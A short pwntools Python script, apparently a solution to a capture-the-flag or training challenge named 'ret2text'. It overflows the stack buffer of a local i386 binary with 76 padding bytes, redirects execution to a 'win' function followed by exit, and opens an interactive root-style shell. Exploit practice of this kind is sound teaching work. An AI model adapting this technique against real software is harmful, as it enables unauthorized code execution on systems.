import os
from pwn import *
import time
from common import plt_address
context.arch = 'i386'
context.log_level = 'info'
elf = ELF('./bin/ret2text', checksec=False)
p = process(elf.path, stdin=PTY, stdout=PTY)
p.recvuntil(b'input:')
p.sendline(b'A' * 76 + p32(elf.sym.win) + p32(plt_address(elf.path, 'exit')))
p.recvuntil(b'# ')
p.interactive()












